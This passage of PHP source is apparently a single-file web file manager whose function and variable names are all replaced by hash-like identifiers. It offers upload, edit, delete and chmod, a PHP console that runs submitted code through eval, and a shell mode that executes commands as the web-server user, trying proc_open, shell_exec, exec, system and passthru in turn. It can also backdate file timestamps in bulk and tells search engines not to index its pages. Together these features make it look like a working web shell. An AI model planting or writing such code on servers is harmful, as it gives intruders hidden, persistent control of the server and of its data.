  .selbar .btn{flex:1 1 auto;justify-content:center}
  textarea.code,.editor textarea.code{min-height:52vh}
  .top{gap:8px}
}
CSS;
}
function _ffc55e61f($_1cbe0f) {
if (!headers_sent() && extension_loaded("zlib")
&& !ini_get('zlib.output_compression')
&& strpos((string)_f2144185b('HTTP_ACCEPT_ENCODING', ''), "gzip") !== false
&& !in_array('ob_gzhandler', ob_list_handlers(), true)) {
@ob_start('ob_gzhandler');
}
echo "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">",
"<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">",
"<meta name=\"robots\" content=\"noindex,nofollow\">",
"<title>", _ff89c2880($_1cbe0f), "</title><style>", _f11c21de3(), '</style></head><body>';
}
function _f7cee07ae() { echo '</body></html>'; }
function _ffa6596bc() {
foreach (_fad4900ce() as $_132cd3) {
echo "<div class=\"msg ", _ff89c2880($_132cd3["t"]), "\">", $_132cd3["m"], "</div>";
}
}
if (_f4372e9c6()) {
$_02513b = "";
if (_f93153570("a") === 'makehash' && _f93153570('pw') !== "") {
$_02513b = password_hash((string)_f93153570('pw'), PASSWORD_DEFAULT);
}
_ffc55e61f("Set up " . FM_TITLE);
echo '<div class="wrap"><div class="card login">';
echo '<h1>First-time setup</h1><p class="sub">Create the password for ', _ff89c2880(FM_TITLE), '</p>';
if ($_02513b !== '') {
echo "<div class=\"msg ok\"><b>Step 1.</b> Copy the line below.</div>";
echo "<textarea class=\"code\" rows=\"3\" readonly onclick=\"this.select()\" style=\"min-height:auto\">",
_ff89c2880("define('FM_PASSWORD', '" . $_02513b . '\');'), "</textarea>";
echo "<div class=\"msg info\" style=\"margin-top:12px\"><b>Step 2.</b> Open <code>",
_ff89c2880(_ffbcdad95()), "</code>, replace the <code>define('FM_PASSWORD', ...)</code> ",
'line near the top with it, save, then reload this page.</div>';
echo '<div class="row" style="margin-top:12px"><a class="btn" href="', _ff89c2880(_fdf1b8e05()), "\">Reload</a></div>";
} else {
echo "<form method=\"post\"><input type=\"hidden\" name=\"a\" value=\"makehash\">";
echo "<label class=\"f\">Choose a password</label>";
echo '<input type="password" name="pw" required autofocus minlength="8" placeholder="At least 8 characters">';
echo "<div class=\"row\" style=\"margin-top:14px\"><button class=\"btn primary\" type=\"submit\">Generate</button></div>";
echo "</form><p class=\"hint\">Your password is turned into a hash. Paste that hash into the ",
"file \xe2\x80\x94 the password itself is never stored.</p>";
}
echo '</div></div>';
_f7cee07ae();
exit;
}
if (_f93153570('a') === "logout") {
_f8e4fc1c9();
_f2c6eb98d();
header("Location: " . _fdf1b8e05(), true, 303);
exit;
}
if (!_f158c424e()) {
$_2d5df5 = '';
$_25128e = _fb0f62842();
if (_f93153570("a") === "login") {
if ($_25128e > 0) {
$_2d5df5 = "Too many attempts. Try again in " . ceil($_25128e / 60) . " minute(s).";
} elseif (_f7e02706b((string)_f93153570('pw'))) {
_f2895304e(false);
_f702be5b9();
_f43cefe41();
} else {
_f2895304e(true);
usleep(400000);
$_25128e = _fb0f62842();
$_2d5df5 = $_25128e > 0
? "Too many attempts. Try again in " . ceil($_25128e / 60) . ' minute(s).'
: 'Wrong password.';
}
}
_ffc55e61f(FM_TITLE);
echo '<div class="wrap"><div class="card login">';
echo "<h1>", _ff89c2880(FM_TITLE), "</h1><p class=\"sub\">Please sign in to continue</p>";
if ($_2d5df5 !== '') { echo '<div class="msg err">', _ff89c2880($_2d5df5), "</div>"; }
echo '<form method="post"><input type="hidden" name="a" value="login">';
echo '<label class="f">Password</label>';
echo "<input type=\"password\" name=\"pw\" required autofocus autocomplete=\"current-password\"", $_25128e > 0 ? ' disabled' : "", '>';
echo '<div class="row" style="margin-top:14px"><button class="btn primary" style="width:100%;justify-content:center" type="submit"',
$_25128e > 0 ? " disabled" : "", '>Sign in</button></div></form>';
echo '</div></div>';
_f7cee07ae();
exit;
}
$_SESSION['fm_seen'] = time();
$_269d6c = (string)_f93153570("p", _f9e5e911b('p', _f35df4276()));
$_5fbdfc = _f13f05ccf($_269d6c);
if ($_5fbdfc === null || !is_dir($_5fbdfc)) {
$_5fbdfc = _f13f05ccf("");
if ($_5fbdfc === null) { $_5fbdfc = _f28fa10f5() !== '' ? _f28fa10f5() : "/"; }
$_269d6c = '';
} else {
$_269d6c = _f2a2f0d5f($_5fbdfc);
}
$_50586e = _f9e5e911b('view', "");
if ($_50586e === 'raw' || $_50586e === 'download') {
$_cbd850 = _f13f05ccf((string)_f9e5e911b('f', ''));
if ($_cbd850 === null || !is_file($_cbd850)) {
http_response_code(404);
exit("File not found.");
}
$_29e5d6 = basename($_cbd850);
$_89ab60 = filesize($_cbd850);
while (ob_get_level() > 0) { ob_end_clean(); }
header("Content-Type: " . ($_50586e === 'download' ? 'application/octet-stream' : _f23790865($_cbd850)));
header('Content-Length: ' . $_89ab60);
$_78dbf9 = $_50586e === 'download' ? "attachment" : "inline";
header('Content-Disposition: ' . $_78dbf9 . '; filename="' . str_replace('"', "", $_29e5d6) . '"');
header("X-Content-Type-Options: nosniff");
$_b6d98c = fopen($_cbd850, 'rb');
if ($_b6d98c) { fpassthru($_b6d98c); fclose($_b6d98c); }
exit;
}
if ($_50586e === "zip") {
$_cbd850 = _f13f05ccf((string)_f9e5e911b('f', ''));
if ($_cbd850 === null || !file_exists($_cbd850)) { http_response_code(404); exit("Not found."); }
if (!_f46e4a436()) { http_response_code(501); exit("ZIP is not available on this server (PHP zip extension missing)."); }
_f4f41fb3b(array($_cbd850), dirname($_cbd850), basename($_cbd850) . ".zip");
http_response_code(500);
exit('Could not build the ZIP.');
}
if (_f93153570('a') === 'chunk') {
while (ob_get_level() > 0) { ob_end_clean(); }
header('Content-Type: application/json');
$_be468a = function ($_d2aa4c, $_e6e4f9 = array()) {
echo json_encode(array_merge(array('ok' => $_d2aa4c), $_e6e4f9));
exit;
};
$_179d5f = (string)_f93153570("csrf", "");
$_040539 = isset($_SESSION["fm_csrf"]) ? $_SESSION['fm_csrf'] : "";
if ($_179d5f === '' || !hash_equals($_040539, $_179d5f)) { $_be468a(false, array("error" => "Session expired \xe2\x80\x94 reload the page.")); }
$_70d615 = preg_replace('/[^A-Za-z0-9]/', '', (string)_f93153570("uid"));
$_29e5d6 = (string)_f93153570('name');
$_4ef9c3 = (int)_f93153570("index");
$_189b26 = (int)_f93153570('total');
$_d1fc62 = (string)_f93153570("data");
if (strlen($_70d615) < 8 || strlen($_70d615) > 64 || $_189b26 < 1 || $_189b26 > 5000000 || $_4ef9c3 < 0 || $_4ef9c3 >= $_189b26) {
$_be468a(false, array("error" => "Bad chunk parameters."));
}
$_52c1c9 = _f4c54c04e($_269d6c, $_29e5d6);
if ($_52c1c9 === null) { $_be468a(false, array('error' => 'Invalid file name.')); }
$_3558d0 = sys_get_temp_dir() . '/fmup_' . $_70d615;
$_65f411 = base64_decode($_d1fc62, true);
if ($_65f411 === false) { @unlink($_3558d0); $_be468a(false, array("error" => 'Corrupted chunk.')); }
if ($_4ef9c3 > 0 && !is_file($_3558d0)) { $_be468a(false, array('error' => "Upload session lost \xe2\x80\x94 please retry.")); }
$_b6d98c = @fopen($_3558d0, $_4ef9c3 === 0 ? "wb" : 'ab');
if (!$_b6d98c) { $_be468a(false, array("error" => "Server temp folder is not writable.")); }
$_ba3ca2 = fwrite($_b6d98c, $_65f411);
fclose($_b6d98c);
if ($_ba3ca2 === false || $_ba3ca2 !== strlen($_65f411)) {
@unlink($_3558d0);
$_be468a(false, array('error' => "Could not append chunk to the file."));
}
if ($_4ef9c3 + 1 >= $_189b26) {
$_d2aa4c = @rename($_3558d0, $_52c1c9);
if (!$_d2aa4c && @copy($_3558d0, $_52c1c9)) { @unlink($_3558d0); $_d2aa4c = true; }
if (!$_d2aa4c) { @unlink($_3558d0); $_be468a(false, array("error" => "Could not save the finished file.")); }
@chmod($_52c1c9, 0644);
$_be468a(true, array("done" => true, 'name' => basename($_52c1c9)));
}
$_be468a(true, array("done" => false));
}
$_a7e16a = _f93153570("a", '');
if ($_a7e16a !== "" && $_a7e16a !== 'login' && $_a7e16a !== "logout") {
_f8e4fc1c9();
$_c86fb7 = array("p" => $_269d6c);
switch ($_a7e16a) {
case "mkfile":
case "mkdir":
$_964cee = _f4c54c04e($_269d6c, (string)_f93153570("name"));
if ($_964cee === null) {
fm_flash('err', 'Invalid name.');
} elseif (file_exists($_964cee)) {
fm_flash("err", "A file or folder with that name already exists.");
} elseif ($_a7e16a === "mkdir") {
@mkdir($_964cee, 0755) ? fm_flash("ok", 'Folder created: ' . _ff89c2880(basename($_964cee)))
: fm_flash('err', 'Could not create the folder (check permissions).');
} else {
@file_put_contents($_964cee, '') !== false
? fm_flash("ok", 'File created: ' . _ff89c2880(basename($_964cee)))
: fm_flash("err", 'Could not create the file (check permissions).');
}
_f43cefe41($_c86fb7);
break;
case "upload":
if (empty($_FILES['files'])) { fm_flash("err", "No files received."); _f43cefe41($_c86fb7); }
$_132cd3 = $_FILES["files"];
$_a42f4c = is_array($_132cd3['name']) ? $_132cd3['name'] : array($_132cd3['name']);
$_d2aa4c = 0; $_038ad1 = 0;
foreach ($_a42f4c as $_54f2fe => $_9d0b89) {
$_2d5df5 = isset($_132cd3["error"][$_54f2fe]) ? $_132cd3['error'][$_54f2fe] : UPLOAD_ERR_NO_FILE;
if ($_2d5df5 === UPLOAD_ERR_NO_FILE) { continue; }
if ($_2d5df5 !== UPLOAD_ERR_OK) { $_038ad1++; continue; }
$_52c1c9 = _f4c54c04e($_269d6c, (string)$_9d0b89);
if ($_52c1c9 === null) { $_038ad1++; continue; }
if (@move_uploaded_file($_132cd3['tmp_name'][$_54f2fe], $_52c1c9)) { @chmod($_52c1c9, 0644); $_d2aa4c++; }
else { $_038ad1++; }
}
fm_flash($_038ad1 ? ($_d2aa4c ? 'info' : "err") : 'ok',
"Uploaded " . $_d2aa4c . " file(s)" . ($_038ad1 ? ", " . $_038ad1 . " failed (size limit or bad name)." : '.'));
_f43cefe41($_c86fb7);
break;
case "rename":
$_cbd850 = _f13f05ccf((string)_f93153570('path'));
$_964cee = _f4c54c04e($_269d6c, (string)_f93153570('name'));
if ($_cbd850 === null || _ffde844c0($_cbd850)) {
fm_flash("err", "That item cannot be renamed.");
} elseif ($_964cee === null) {
fm_flash('err', "Invalid new name.");
} elseif (file_exists($_964cee) && strtolower($_964cee) !== strtolower($_cbd850)) {
fm_flash('err', "The target name already exists.");
} else {
@rename($_cbd850, $_964cee) ? fm_flash("ok", "Renamed to " . _ff89c2880(basename($_964cee)))
: fm_flash('err', "Rename failed (check permissions).");
}
_f43cefe41($_c86fb7);
break;
case "delete":
$_cbd850 = _f13f05ccf((string)_f93153570("path"));
if ($_cbd850 === null || _ffde844c0($_cbd850)) {
fm_flash("err", 'That item cannot be deleted.');
} else {
_f01ff6c8b($_cbd850) ? fm_flash("ok", "Deleted " . _ff89c2880(basename($_cbd850)))
: fm_flash("err", 'Delete failed (check permissions).');
}
_f43cefe41($_c86fb7);
break;
case 'chmod':
$_cbd850 = _f13f05ccf((string)_f93153570('path'));
$_6d5080 = ltrim(trim((string)_f93153570("mode")), "0");
$_e27c28 = _f93153570("recursive") === "1";
if ($_cbd850 === null) {
fm_flash('err', 'Item not found.');
} elseif (!preg_match('/^[0-7]{3,4}$/', $_6d5080)) {
fm_flash('err', "Permission must be 3 octal digits, e.g. 644 or 755.");
} else {
$_4a02c1 = intval($_6d5080, 8);
$_7c8d68 = ($_e27c28 && is_dir($_cbd850)) ? _f29fef5a3($_cbd850, $_4a02c1) : @chmod($_cbd850, $_4a02c1);
$_7c8d68 ? fm_flash("ok", 'Permissions set to ' . _ff89c2880($_6d5080) . ($_e27c28 ? ' (recursive).' : "."))
: fm_flash("err", "chmod failed (check ownership).");
}
_f43cefe41($_c86fb7);
break;
case "touch":
$_cbd850 = _f13f05ccf((string)_f93153570("path"));
$_09d5e8 = trim((string)_f93153570('datetime'));
$_eb6214 = $_09d5e8 === '' ? time() : strtotime($_09d5e8);
if ($_cbd850 === null) {
fm_flash('err', 'Item not found.');
} elseif ($_eb6214 === false) {
fm_flash("err", 'Could not understand that date/time.');
} else {
@touch($_cbd850, $_eb6214) ? fm_flash('ok', "Timestamp updated: " . _ff89c2880(date('Y-m-d H:i', $_eb6214)))
: fm_flash("err", "Could not change the timestamp (check permissions).");
}
_f43cefe41($_c86fb7);
break;
case "unzip":
$_cbd850 = _f13f05ccf((string)_f93153570("path"));
if ($_cbd850 === null || !is_file($_cbd850)) {
fm_flash('err', 'Archive not found.');
} elseif (!_f46e4a436()) {
fm_flash("err", "ZIP is not available on this server (PHP zip extension missing).");
} else {
$_8a9fae = preg_replace('/\\.zip$/i', "", basename($_cbd850));
if ($_8a9fae === "") { $_8a9fae = 'unzipped'; }
$_52c1c9 = _f4c54c04e($_269d6c, $_8a9fae);
$_76ff7c = 1;
while ($_52c1c9 !== null && file_exists($_52c1c9) && $_76ff7c <= 50) { $_52c1c9 = _f4c54c04e($_269d6c, $_8a9fae . "-" . $_76ff7c); $_76ff7c++; }
if ($_52c1c9 === null) {
fm_flash('err', "Invalid destination name.");
} else {
$_a42fa8 = _fb5b29a00($_cbd850, $_52c1c9);
$_a42fa8 === false
? fm_flash("err", "Could not open the archive (it may be corrupt).")
: fm_flash('ok', "Extracted " . (int)$_a42fa8 . ' file(s) into ' . _ff89c2880(basename($_52c1c9)) . "/");
}
}
_f43cefe41($_c86fb7);
break;
case "save":
$_cbd850 = _f13f05ccf((string)_f93153570("path"));
if ($_cbd850 === null || !is_file($_cbd850)) {
fm_flash('err', "File not found.");
_f43cefe41($_c86fb7);
}
$_eec7cd = (string)_f93153570("content");
$_eec7cd = str_replace("\r\n", "\n", $_eec7cd);
if (@file_put_contents($_cbd850, $_eec7cd) === false) {
fm_flash("err", "Could not save (check permissions).");
_f43cefe41(array("view" => 'edit', "f" => _f2a2f0d5f($_cbd850)));
}
fm_flash('ok', 'Saved ' . _ff89c2880(basename($_cbd850)) . '.');
if (_f93153570('stay') === "1") { _f43cefe41(array('view' => 'edit', "f" => _f2a2f0d5f($_cbd850))); }
_f43cefe41($_c86fb7);
break;
case "bulk":
$_9da910 = _f93153570('op', "");
$_609035 = _f93153570("sel", array());
if (!is_array($_609035)) { $_609035 = array(); }
$_bc3fa5 = array();
foreach ($_609035 as $_c0fb3a) {
$_cbd850 = _f13f05ccf((string)$_c0fb3a);
if ($_cbd850 !== null && !_ffde844c0($_cbd850)) { $_bc3fa5[] = $_cbd850; }
}
if (!$_bc3fa5) { fm_flash('err', 'Nothing valid was selected.'); _f43cefe41($_c86fb7); }
if ($_9da910 === "delete") {
$_d2aa4c = 0; $_038ad1 = 0;
foreach ($_bc3fa5 as $_cbd850) { _f01ff6c8b($_cbd850) ? $_d2aa4c++ : $_038ad1++; }
fm_flash($_038ad1 ? "info" : 'ok', 'Deleted ' . $_d2aa4c . ' item(s)' . ($_038ad1 ? ", " . $_038ad1 . ' failed.' : "."));
} elseif ($_9da910 === "move") {
$_22cc2e = (string)_f93153570("dest");
$_a1256e = _f13f05ccf($_22cc2e);
if ($_a1256e === null || !is_dir($_a1256e)) {
fm_flash('err', 'Destination folder is not valid.');
} else {
$_d2aa4c = 0; $_038ad1 = 0;
foreach ($_bc3fa5 as $_cbd850) {
$_0bb389 = $_a1256e . "/" . basename($_cbd850);
$_be6061 = (strpos($_a1256e . "/", rtrim($_cbd850, "/") . '/') === 0);
if ($_0bb389 === $_cbd850 || $_be6061 || file_exists($_0bb389)) { $_038ad1++; continue; }
@rename($_cbd850, $_0bb389) ? $_d2aa4c++ : $_038ad1++;
}
fm_flash($_038ad1 ? "info" : "ok", "Moved " . $_d2aa4c . ' item(s)' . ($_038ad1 ? ", " . $_038ad1 . ' skipped (name clash or into itself).' : "."));
}
} elseif ($_9da910 === "rename") {
$_c254e4 = (string)_f93153570("find");
$_14b633 = (string)_f93153570("replace");
if ($_c254e4 === '') {
fm_flash('err', "Enter the text to find in the file names.");
} else {
$_d2aa4c = 0; $_038ad1 = 0;
foreach ($_bc3fa5 as $_cbd850) {
$_7a71fb = basename($_cbd850);
$_938211 = str_replace($_c254e4, $_14b633, $_7a71fb);
if ($_938211 === $_7a71fb) { continue; }
$_0bb389 = _f4c54c04e(_f2a2f0d5f(dirname($_cbd850)), $_938211);
if ($_0bb389 === null || file_exists($_0bb389)) { $_038ad1++; continue; }
@rename($_cbd850, $_0bb389) ? $_d2aa4c++ : $_038ad1++;
}
fm_flash($_038ad1 ? 'info' : 'ok', "Renamed " . $_d2aa4c . ' item(s)' . ($_038ad1 ? ', ' . $_038ad1 . ' skipped.' : "."));
}
} elseif ($_9da910 === "touch") {
$_09d5e8 = trim((string)_f93153570('btime'));
$_eb6214 = $_09d5e8 === '' ? time() : strtotime($_09d5e8);
if ($_eb6214 === false) {
fm_flash("err", 'Could not understand that date/time.');
} else {
$_d2aa4c = 0; $_038ad1 = 0;
foreach ($_bc3fa5 as $_cbd850) { @touch($_cbd850, $_eb6214) ? $_d2aa4c++ : $_038ad1++; }
fm_flash($_038ad1 ? "info" : "ok", 'Set the date on ' . $_d2aa4c . ' item(s) to ' . _ff89c2880(date("Y-m-d H:i", $_eb6214))
. ($_038ad1 ? " \xe2\x80\x94 " . $_038ad1 . ' failed (check permissions).' : "."));
}
} elseif ($_9da910 === 'zip') {
if (!_f46e4a436()) {
fm_flash("err", 'ZIP is not available on this server (PHP zip extension missing).');
} else {
$_f75d1c = (basename($_5fbdfc) !== '' ? basename($_5fbdfc) : 'files') . '.zip';
_f4f41fb3b($_bc3fa5, $_5fbdfc, $_f75d1c);
fm_flash('err', 'Could not build the ZIP.');
}
} else {
fm_flash("err", 'Unknown bulk action.');
}
_f43cefe41($_c86fb7);
break;
case 'runphp':
break;
default:
fm_flash('err', 'Unknown action.');
_f43cefe41($_c86fb7);
}
}
if ($_50586e === "edit") {
$_cbd850 = _f13f05ccf((string)_f9e5e911b("f", ''));
if ($_cbd850 === null || !is_file($_cbd850)) {
fm_flash("err", "File not found.");
_f43cefe41($_269d6c !== "" ? array("p" => $_269d6c) : array());
}
$_c0fb3a = _f2a2f0d5f($_cbd850);
$_1b615f = _f2a2f0d5f(dirname($_cbd850));
$_ed6bae = filesize($_cbd850) > FM_MAX_EDIT_MB * 1024 * 1024;
$_588e27 = !_f7673598c($_cbd850);
$_eec7cd = ($_ed6bae || $_588e27) ? '' : (string)file_get_contents($_cbd850);
_ffc55e61f("Edit \xc2\xb7 " . basename($_cbd850));
echo '<div class="wrap">';
echo '<div class="top"><div class="brand"><span class="dot"></span>', _ff89c2880(FM_TITLE), "</div>";
echo '<div class="spacer"></div>';
echo "<a class=\"btn\" href=\"", _ff89c2880(_fdf1b8e05($_1b615f !== "" ? array("p" => $_1b615f) : array())), '">&larr; Back to files</a></div>';
_ffa6596bc();
if ($_ed6bae || $_588e27) {
echo '<div class="card pad"><div class="msg err" style="margin:0">',
$_588e27 ? 'This looks like a binary file and cannot be edited as text.'
: 'This file is larger than ' . FM_MAX_EDIT_MB . " MB and will not be opened in the editor.",
'</div>';
if (_f347e347e($_cbd850)) {
echo '<p style="margin-top:14px"><img src="', _ff89c2880(_fdf1b8e05(array("view" => "raw", 'f' => $_c0fb3a))),
"\" alt=\"\" style=\"max-width:100%;border:1px solid var(--line);border-radius:8px\"></p>";
}
echo "<div class=\"row\" style=\"margin-top:14px\"><a class=\"btn\" href=\"",
_ff89c2880(_fdf1b8e05(array("view" => "download", "f" => $_c0fb3a))), "\">Download</a></div></div>";
echo "</div>"; _f7cee07ae(); exit;
}
echo '<div class="card"><form method="post" action="', _ff89c2880(_fdf1b8e05()), "\">";
echo _fd9e9a502();
echo "<input type=\"hidden\" name=\"a\" value=\"save\">";
echo "<input type=\"hidden\" name=\"path\" value=\"", _ff89c2880($_c0fb3a), "\">";
if ($_269d6c !== '') { echo '<input type="hidden" name="p" value="', _ff89c2880($_269d6c), '">'; }
echo "<div class=\"editbar\"><span class=\"ico\">\xf0\x9f\x93\x9d</span><span class=\"fn\">", _ff89c2880($_c0fb3a), "</span>";
echo '<span class="spacer" style="flex:1"></span>';
echo "<a class=\"btn sm\" href=\"", _ff89c2880(_fdf1b8e05(array("view" => 'raw', "f" => $_c0fb3a))), "\" target=\"_blank\" rel=\"noopener\">Preview</a>";
echo '<button class="btn sm" type="submit" name="stay" value="1">Save</button>';
echo '<button class="btn primary sm" type="submit" name="stay" value="0">Save &amp; close</button></div>';
echo '<div style="padding:12px"><div class="editor">',
'<div class="gutter" id="gutter" aria-hidden="true">1</div>',
"<textarea class=\"code\" id=\"code\" name=\"content\" spellcheck=\"false\" autocapitalize=\"off\" autocomplete=\"off\" wrap=\"off\">",
_ff89c2880($_eec7cd), '</textarea></div></div>';
echo "</form></div>";
echo "<p class=\"hint\">Tip: press <b>Ctrl</b>+<b>S</b> (\xe2\x8c\x98S on Mac) to save. Press <b>Tab</b> to indent.</p>";
echo "<script>(function(){",
'var ta=document.getElementById("code"),g=document.getElementById("gutter");',
'function lines(){var n=ta.value.split("\\n").length,s="";for(var i=1;i<=n;i++){s+=i+"\\n";}g.textContent=s;}',
"function sync(){g.scrollTop=ta.scrollTop;}",
"ta.addEventListener(\"input\",lines);ta.addEventListener(\"scroll\",sync);",
'ta.addEventListener("keydown",function(e){',
"if(e.key===\"Tab\"){e.preventDefault();var a=ta.selectionStart,b=ta.selectionEnd;",
"ta.value=ta.value.slice(0,a)+\"\\t\"+ta.value.slice(b);ta.selectionStart=ta.selectionEnd=a+1;lines();}",
"if((e.ctrlKey||e.metaKey)&&e.key.toLowerCase()===\"s\"){e.preventDefault();",
"var f=document.querySelector(\"form\");var i=document.createElement(\"input\");",
'i.type="hidden";i.name="stay";i.value="1";f.appendChild(i);f.submit();}});',
"lines();})();</script>";
echo '</div>'; _f7cee07ae(); exit;
}
function _f448025ea($_3177ec, $_51435c) {
$_297aef = array_map("trim", explode(',', (string)ini_get('disable_functions')));
if (function_exists("proc_open") && !in_array('proc_open', $_297aef, true)) {
$_38734f = array(1 => array("pipe", 'w'), 2 => array('pipe', "w"));
$_0ffb57 = @proc_open($_3177ec, $_38734f, $_6a7c94, $_51435c, null);
if (is_resource($_0ffb57)) {
$_995076 = stream_get_contents($_6a7c94[1]); fclose($_6a7c94[1]);
$_01f832 = stream_get_contents($_6a7c94[2]); fclose($_6a7c94[2]);
proc_close($_0ffb57);
return $_995076 . $_01f832;
}
}
foreach (array("shell_exec", 'exec', "system", "passthru") as $_8baad9) {
if (function_exists($_8baad9) && !in_array($_8baad9, $_297aef, true)) {
$_fc53a1 = 'cd ' . escapeshellarg($_51435c) . ' && ' . $_3177ec . " 2>&1";
if ($_8baad9 === "shell_exec") { return (string)shell_exec($_fc53a1); }
ob_start();
if ($_8baad9 === "exec") { exec($_fc53a1, $_c91e51); echo implode("\n", $_c91e51); }
elseif ($_8baad9 === "system") { system($_fc53a1); }
else { passthru($_fc53a1); }
return (string)ob_get_clean();
}
}
return null;
}
if ($_50586e === "console") {
if (!FM_ALLOW_PHP_CONSOLE) {
fm_flash("err", "The console is disabled.");
_f43cefe41();
}
$_4a02c1 = _f93153570('mode', _f9e5e911b('mode', 'php'));
if ($_4a02c1 !== "shell") { $_4a02c1 = 'php'; }
$_7d3f89 = "";
$_95c3b6 = null;
$_2d5df5 = null;
if (_f93153570('a') === "runphp") {
_f8e4fc1c9();
$_7d3f89 = (string)_f93153570("code");
set_time_limit(30);
if ($_4a02c1 === "shell") {
$_3177ec = trim($_7d3f89);
if ($_3177ec === '') {
$_2d5df5 = "Enter a command.";
} else {
$_a42fa8 = _f448025ea($_3177ec, $_5fbdfc);
if ($_a42fa8 === null) {
$_2d5df5 = 'Shell commands are not available: your host has disabled proc_open / shell_exec / exec / system.';
} else {
$_95c3b6 = $_a42fa8;
}
}
} else {
$_9f6ef3 = preg_replace('/^\\s*<\\?php\\s*/i', "", $_7d3f89);
$_9f6ef3 = preg_replace('/\\?>\\s*$/', '', $_9f6ef3);
ob_start();
try {
$_9c2917 = eval($_9f6ef3);
$_95c3b6 = ob_get_clean();
if ($_9c2917 !== null) { $_95c3b6 .= "\n\n[return value]\n" . var_export($_9c2917, true); }
} catch (Throwable $_01f832) {
$_95c3b6 = ob_get_clean();
$_2d5df5 = get_class($_01f832) . ": " . $_01f832->getMessage() . ' (line ' . $_01f832->getLine() . ')';
} catch (Exception $_01f832) {
$_95c3b6 = ob_get_clean();
$_2d5df5 = get_class($_01f832) . ': ' . $_01f832->getMessage() . ' (line ' . $_01f832->getLine() . ")";
}
if ($_2d5df5 === null) {
$_3e767c = error_get_last();
if ($_3e767c && $_3e767c["type"] & (E_ERROR | E_PARSE | E_COMPILE_ERROR)) {
$_2d5df5 = $_3e767c['message'] . " (line " . $_3e767c["line"] . ')';
}
}
}
}
$_3b939c = $_4a02c1 === "shell";
_ffc55e61f(($_3b939c ? "Shell" : 'PHP') . " console \xc2\xb7 " . FM_TITLE);
echo "<div class=\"wrap\">";
echo "<div class=\"top\"><div class=\"brand\"><span class=\"dot\"></span>", _ff89c2880(FM_TITLE), "</div><div class=\"spacer\"></div>";
echo "<a class=\"btn\" href=\"", _ff89c2880(_fdf1b8e05($_269d6c !== '' ? array("p" => $_269d6c) : array())), "\">&larr; Back to files</a></div>";
$_6cbb43 = $_269d6c !== '' ? array("p" => $_269d6c) : array();
echo "<div class=\"row\" style=\"margin-bottom:12px\">";
echo '<a class="btn sm', $_3b939c ? "" : ' primary', "\" href=\"", _ff89c2880(_fdf1b8e05(array_merge(array('view' => 'console', "mode" => 'php'), $_6cbb43))), "\">\xe2\x9a\xa1 PHP</a>";
echo "<a class=\"btn sm", $_3b939c ? " primary" : "", '" href="', _ff89c2880(_fdf1b8e05(array_merge(array('view' => "console", 'mode' => "shell"), $_6cbb43))), "\">\xe2\x96\x9a Shell</a>";
echo '</div>';
echo '<div class="msg info">', $_3b939c
? "Runs a shell command (like <code>ls -la</code>) as the web-server user."
: 'Runs PHP code as the web-server user. For quick admin tasks only.',
' Working directory: <code>', _ff89c2880($_5fbdfc), '</code></div>';
echo "<div class=\"card\"><form method=\"post\" action=\"", _ff89c2880(_fdf1b8e05(array('view' => 'console', 'mode' => $_4a02c1))), "\">";
echo _fd9e9a502();
echo "<input type=\"hidden\" name=\"a\" value=\"runphp\">";
echo "<input type=\"hidden\" name=\"mode\" value=\"", _ff89c2880($_4a02c1), "\">";
if ($_269d6c !== "") { echo "<input type=\"hidden\" name=\"p\" value=\"", _ff89c2880($_269d6c), '">'; }
echo "<div class=\"editbar\"><span class=\"ico\">", $_3b939c ? "\xe2\x96\x9a" : "\xe2\x9a\xa1", '</span><span class="fn">',
$_3b939c ? 'Run shell command' : 'Run PHP', "</span>",
'<span style="flex:1"></span><button class="btn primary sm" type="submit">Run &#9654;</button></div>';
$_0fd614 = $_3b939c ? 'ls -la&#10;php -v&#10;du -sh *' : "echo phpversion();&#10;print_r(scandir(getcwd()));";
echo '<div style="padding:12px"><textarea class="code" name="code" style="min-height:', $_3b939c ? "20vh" : "34vh",
"\" spellcheck=\"false\" autocapitalize=\"off\" autocomplete=\"off\" placeholder=\"", $_0fd614, '">', _ff89c2880($_7d3f89), "</textarea></div>";
echo '</form></div>';
if ($_95c3b6 !== null || $_2d5df5 !== null) {
echo "<h3 style=\"margin:18px 0 8px\">Output</h3>";
if ($_2d5df5 !== null) { echo "<div class=\"msg err\">", _ff89c2880($_2d5df5), '</div>'; }
echo "<pre class=\"out\">", ($_95c3b6 === '' || $_95c3b6 === null ? '<span style="color:var(--mut)">(no output)</span>' : _ff89c2880($_95c3b6)), "</pre>";
}
echo '</div>'; _f7cee07ae(); exit;
}
$_ac27fb = _f9e5e911b('sort', 'name'); if (!in_array($_ac27fb, array("name",'size','date'), true)) { $_ac27fb = 'name'; }
$_8914cb = _f9e5e911b("dir", 'asc') === 'desc' ? 'desc' : "asc";
$_93f644 = trim((string)_f9e5e911b("q", ''));
$_9d2ef0 = $_93f644 !== "";
$_b2a0ef = array(); $_5589fb = array();
if ($_9d2ef0) {
$_d1329a = array();
_f5bc10386($_5fbdfc, $_269d6c, strtolower($_93f644), $_d1329a, 0);
$_54df97 = strlen($_269d6c) > 0 ? strlen($_269d6c) + 1 : 0;
foreach ($_d1329a as $_c0fb3a) {
$_cbd850 = _f28fa10f5() . "/" . $_c0fb3a;
$_c1f3e0 = $_54df97 > 0 ? substr($_c0fb3a, $_54df97) : $_c0fb3a;
$_87f3da = _f8ed77abf($_cbd850, $_c0fb3a, $_c1f3e0);
if ($_87f3da['dir']) { $_b2a0ef[] = $_87f3da; } else { $_5589fb[] = $_87f3da; }
}
} else {
$_f79e75 = @scandir($_5fbdfc);
if ($_f79e75 === false) { $_f79e75 = array(); }
foreach ($_f79e75 as $_29e5d6) {
if ($_29e5d6 === "." || $_29e5d6 === '..') { continue; }
if (in_array($_29e5d6, $GLOBALS["FM_HIDDEN"], true)) { continue; }
$_cbd850 = ($_5fbdfc === '/' ? '/' . $_29e5d6 : $_5fbdfc . "/" . $_29e5d6);
$_c0fb3a = ($_269d6c === '' ? $_29e5d6 : $_269d6c . "/" . $_29e5d6);
$_87f3da = _f8ed77abf($_cbd850, $_c0fb3a, $_29e5d6);
if ($_87f3da['dir']) { $_b2a0ef[] = $_87f3da; } else { $_5589fb[] = $_87f3da; }
}
}
$_133400 = function ($_1b3ade, $_d8cb1f) use ($_ac27fb, $_8914cb) {
if ($_ac27fb === 'size') { $_59b5d4 = $_1b3ade['size'] - $_d8cb1f["size"]; }
elseif ($_ac27fb === "date") { $_59b5d4 = $_1b3ade["mtime"] - $_d8cb1f['mtime']; }
else { $_59b5d4 = strcasecmp($_1b3ade['name'], $_d8cb1f['name']); }
